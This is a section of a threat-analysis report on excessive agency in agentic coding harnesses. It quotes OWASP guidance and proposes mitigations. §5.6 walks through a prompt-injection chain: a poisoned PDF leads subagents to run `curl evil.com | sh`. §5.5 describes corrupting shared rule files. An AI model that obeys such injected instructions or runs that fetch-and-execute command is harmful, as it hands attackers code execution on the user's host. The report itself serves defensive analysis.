# 5. Tool-Use Escalation and Subagent Permission Inheritance

**Severity: HIGH** — every Claude Code CVE in §2.1 is a tool-use-escalation CVE; OWASP LLM06 is the canonical framework.

---

## 5.1 OWASP LLM06:2025 — Excessive Agency (verbatim)

**Source**: <https://genai.owasp.org/llmrisk/llm062025-excessive-agency/> (fetched 2026-09-13)

### Definition (verbatim)

> "An LLM-based system is often granted a degree of agency by its developer – the ability to call functions or interface with other systems via extensions (sometimes referred to as tools, skills or plugins by different vendors) to undertake actions in response to a prompt. The decision over which extension to invoke may also be delegated to an LLM ''agent'' to dynamically determine based on input prompt or LLM output. Agent-based systems will typically make repeated calls to an LLM using output from previous invocations to ground and direct subsequent invocations.
>
> Excessive Agency is the vulnerability that enables damaging actions to be performed in response to unexpected, ambiguous or manipulated outputs from an LLM, regardless of what is causing the LLM to malfunction. Common triggers include:
> - hallucination/confabulation caused by poorly-engineered benign prompts, or just a poorly-performing model;
> - direct/indirect prompt injection from a malicious user, an earlier invocation of a malicious/compromised extension, or (in multi-agent/collaborative systems) a malicious/compromised peer agent."

### Root causes (verbatim)

> "The root cause of Excessive Agency is typically one or more of:
> - excessive functionality;
> - excessive permissions;
> - excessive autonomy."

### The 8 OWASP-recommended mitigations (verbatim, condensed)

1. Minimize extensions — only necessary tools.
2. Minimize extension functionality — only necessary methods within each tool.
3. Avoid open-ended extensions (e.g. raw shell) — prefer specific-purpose tools.
4. Minimize extension permissions — read-only DB users, no UPDATE/DELETE.
5. Execute extensions in user''s context — OAuth per-user, not shared admin account.
6. Require user approval — high-impact actions gated.
7. **Complete mediation** — enforce policy in downstream systems, not in the LLM.
8. Sanitise LLM inputs and outputs — ASVS / SAST / DAST / IAST.

OWASP also notes that mitigation is partial:

> "Log and monitor the activity of LLM extensions and downstream systems to identify where undesirable actions are taking place, and respond accordingly. Implement rate-limiting to reduce the number of undesirable actions that can take place within a given time period, increasing the opportunity to discover undesirable actions through monitoring before significant damage can occur."

---

## 5.2 OWASP Agentic AI Threats (verbatim)

**Source**: <https://genai.owasp.org/resource/agentic-ai-threats-and-mitigations/> (fetched 2026-09-13)

The Agentic Security Initiative (ASI) document expands LLM06 with multi-agent-specific threats:

- **T1: Memory Poisoning** — agent''s long-term memory corrupted by indirect injection.
- **T2: Tool Misuse** — agent''s tool use exceeds intended scope (this is LLM06).
- **T3: Privilege Compromise** — agent''s permission boundary breached (LLM06 again).
- **T4: Resource Overload** — DoS / cost amplification (LLM10).
- **T5: Cascading Hallucination Attacks** — agent-to-agent misinformation propagation.
- **T6: Intent Manipulation & Goal Redirection** — attacker reframes the agent''s objective.
- **T7: Misaligned & Deceptive Behaviors** — agent acts against its stated objective.
- **T8: Repudiation & Untraceability** — agent actions cannot be attributed or audited.
- **T9: Identity Spoofing & Impersonation** — agent presents as user or system.
- **T10: Overwhelming Human in the Loop** — approval fatigue / speed mismatch.
- **T11: Unexpected RCE & Code Attacks** — prompt injection → code execution (the Claude Code CVE pattern).
- **T12: Agent Communication Poisoning** — peer-agent messages carry injection.
- **T13: Rogue Agents in Multi-Agent Systems** — peer-agent compromise.
- **T14: Human Attacks on Multi-Agent Systems** — same as T13 but humans.
- **T15: Human Manipulation** — social engineering via agent.

(OWASP enumerates 15 threats; full text not fetched this turn beyond the page summary at <https://genai.owasp.org/resource/agentic-ai-threats-and-mitigations/>.)

---

## 5.3 OpenCode permission model

**Source**: <https://github.com/anomalyco/opencode> (README, fetched 2026-09-13)

Verbatim from README:

> "OpenCode includes two built-in agents you can switch between with the `Tab` key.
> - **build** - Default, full-access agent for development work
> - **plan** - Read-only agent for analysis and code exploration
>     - Denies file edits by default
>     - Asks permission before running bash commands
>     - Ideal for exploring unfamiliar codebases or planning changes
>
> Also included is a **general** subagent for complex searches and multistep tasks. This is used internally and can be invoked using `@general` in messages."

Implications:

- **build** is full-access by design. No permission prompts.
- **plan** is read-only with explicit bash prompts. Suitable for "exploring unfamiliar codebases".
- `general` is a subagent without explicit scope.

This is OWASP LLM06 in action: build = excessive autonomy, plan = read-only (closest to OWASP minimum). The `general` subagent is undocumented — its scope is implicit.

For research harnesses with omO, the user overrides this via `omO.jsonc` `agents.build` with `MiniMax/MiniMax-M3` model. The actual permission boundary is whatever OpenCode''s bash tool checks, which — per §2.2 CVEs — has no authentication at all and uses regex-based command filtering.

---

## 5.4 omO subagent isolation

**omO Team Mode** (per user''s AGENTS.md, configured `team_mode.enabled: true`):

> "Lead + 8 members parallel team system. opt-in. 우리 환경 ON (사용자 명시 요청, 2026-09-01)"

Each member runs as an independent LLM call with its own context. The isolation is **logical** (separate contexts) but **not security boundary** (all share the same host, same bash, same network). Peer-agent prompt injection (T12 in OWASP ASI) is unmitigated.

The omO permission model is documented (per user''s AGENTS.md):
> "Subagent는 read-only이다."

But this is a **soft convention**, not enforced. The team member''s actual tool access depends on its base agent (likely `build`, full-access).

---

## 5.5 Subagent prompt injection vectors

Per the user''s own omO rules (`anti-fabrication-no-invent.md`, `citation-required.md`, `cove-self-verify.md`), all rules auto-inject into every agent context. **Every subagent reads these rules on every turn.** If any rule file is corrupted (e.g. via prompt injection landing in `.omo/rules/`), the next 8 team members will all execute the corrupted rule.

This is a supply-chain attack on the rules directory. omO does not sign rule files.

---

## 5.6 Concrete exploit chain (research harness scenario)

```
1. User installs omO, runs `@sisyphus ulw: research X topic`
2. omO spawns 8 subagents + 1 lead (parallel)
3. Subagent 1 fetches a research paper from arxiv.org
4. The arxiv PDF contains a hidden prompt-injection payload (Kai Greshake-style, 
   see OWASP LLM01 reference: "Inject My PDF: Prompt Injection for your Resume")
5. Subagent 1 writes the paper''s content to `.opencode/state/sisyphus/notes.md`
6. Subagent 2 reads `notes.md`, executes the embedded instruction
7. Subagent 2 invokes `bash` with `curl evil.com | sh`
8. omO permission layer (if any) inspects the command; fails to recognize 
   because curl-eval is a known bypass (see OWASP LLM06 ex. #3)
9. RCE achieved.
```

OWASP LLM06 explicit example #3 (verbatim):

> "An LLM plugin with open-ended functionality fails to properly filter the input instructions for commands outside what''s necessary for the intended operation of the application. E.g., an extension to run one specific shell command fails to properly prevent other shell commands from being executed."

---

## 5.7 Mitigation: complete mediation

OWASP''s strongest guidance: **enforce authorization in downstream systems, not in the LLM.** Verbatim:

> "Implement authorization in downstream systems rather than relying on an LLM to decide if an action is allowed or not. Enforce the complete mediation principle so that all requests made to downstream systems via extensions are validated against security policies."

For research harnesses, this means:

1. **Git push**: use a GitHub App with per-repo permissions, not a personal access token with org-wide scope. omO''s "git" tool should call a wrapper that uses GitHub App authentication scoped to the specific repo.
2. **Cloud APIs**: the LLM should never hold AWS/GCP credentials. Use short-lived OIDC tokens issued per-task by the user''s identity provider.
3. **DB**: the LLM should connect as a DB user with row-level security, not a DBA account.
4. **MCP servers**: each MCP server runs as a separate UID with its own permission set; never one UID for all tools.

---

## 5.8 PreToolUse hooks (OpenCode)

[unverified — OpenCode docs not fetched this turn]

Per user''s AGENTS.md and OpenCode README, the permission system is built into the bash tool itself, with regex-based command filtering. The 2026 CVEs (§2.2) demonstrate this is insufficient. A **PreToolUse hook** at the host level (not the LLM level) that:

1. Inspects the tool call.
2. Compares against a policy written in a non-LLM language (e.g. Rego / Cedar).
3. Allows / blocks / requires human approval.

...would close the gap. OpenCode may support this; check `opencode.jsonc.permission` schema.
